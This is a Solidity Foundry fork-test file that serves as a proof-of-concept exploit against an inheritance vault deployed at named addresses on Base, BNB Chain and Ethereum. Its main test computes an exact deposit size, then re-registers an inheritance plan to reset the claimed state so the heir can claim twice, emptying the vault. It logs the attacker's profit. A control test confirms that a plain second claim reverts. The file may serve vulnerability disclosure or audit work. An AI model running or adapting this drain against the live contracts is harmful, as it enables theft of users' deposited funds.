// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test} from "forge-std/Test.sol";

interface IMokeeV3x {
    function registerInheritance(address[] calldata, uint256[] calldata, uint256, address) external;
    function deposit() external payable;
    function triggerInheritance(address) external;
    function claimInheritance(address) external;
    function getStats() external view returns (uint256,uint256,uint256);
    function getPlan(address) external view returns (bool,uint256,uint256,uint256,uint256,bool,uint256,bool,address,uint256);
    function protocolFeeBps() external view returns (uint256);
}

contract MokeeOptimizedTest is Test {
    address constant ATTACKER = address(0xA11CE);
    address constant HEIR = address(0xB0B);

    function vault() internal view returns (IMokeeV3x) {
        if (block.chainid == 8453) return IMokeeV3x(0xCeA2BDF46a1806F042B7c6AACa6f63Ce1b3d0089);
        if (block.chainid == 56) return IMokeeV3x(0xcFFFE014D093d6131A1F1D321C8A1fDcdd92de73);
        if (block.chainid == 1) return IMokeeV3x(0x2B343FE5d93B92939Ebf26EDBe7f248f5e029695);
        revert("unsupported chain");
    }

    function test_optimized_exact_drain() public {
        IMokeeV3x m = vault();
        uint256 t0 = block.timestamp;
        uint256 B0 = address(m).balance;
        uint256 feeBps = m.protocolFeeBps();
        assertEq(feeBps, 100);
        // Find largest D such that two claims of net(D) remain solvent against B0 + D.
        uint256 D = (B0 * 10000) / (2 * (10000 - feeBps) - 10000); // B0*100/98
        while (true) {
            uint256 netTmp = D - (D * feeBps) / 10000;
            if (2 * netTmp <= B0 + D) break;
            D--;
        }
        uint256 net = D - (D * feeBps) / 10000;
        assertEq(2 * net, B0 + D, "exact two-claim drain");
        vm.deal(ATTACKER, D + 1 ether);
        address[] memory heirs = new address[](1); heirs[0] = HEIR;
        uint256[] memory shares = new uint256[](1); shares[0] = 10000;
        vm.prank(ATTACKER); m.registerInheritance(heirs, shares, 1, address(0));
        vm.prank(ATTACKER); m.deposit{value: D}();
        vm.warp(t0 + 61); vm.prank(HEIR); m.triggerInheritance(ATTACKER);
        vm.warp(t0 + 182); vm.prank(HEIR); m.claimInheritance(ATTACKER);
        vm.prank(ATTACKER); m.registerInheritance(heirs, shares, 1, address(0));
        vm.prank(HEIR); m.triggerInheritance(ATTACKER);
        vm.warp(t0 + 303); vm.prank(HEIR); m.claimInheritance(ATTACKER);
        assertEq(address(m).balance, 0, "vault fully drained");
        emit log_named_uint("B0", B0);
        emit log_named_uint("D", D);
        emit log_named_uint("net", net);
        emit log_named_uint("attacker profit before gas", address(HEIR).balance);
    }

    function test_control_no_reset_second_claim_reverts() public {
        IMokeeV3x m = vault();
        uint256 t0 = block.timestamp;
        uint256 D = 1 gwei;
        vm.deal(ATTACKER, D);
        address[] memory heirs = new address[](1); heirs[0] = HEIR;
        uint256[] memory shares = new uint256[](1); shares[0] = 10000;
        vm.prank(ATTACKER); m.registerInheritance(heirs, shares, 1, address(0));
        vm.prank(ATTACKER); m.deposit{value: D}();
        vm.warp(t0 + 61); vm.prank(HEIR); m.triggerInheritance(ATTACKER);
        vm.warp(t0 + 182); vm.prank(HEIR); m.claimInheritance(ATTACKER);
        vm.prank(HEIR);
        vm.expectRevert(bytes("MOKEE: Already claimed"));
        m.claimInheritance(ATTACKER);
    }
}
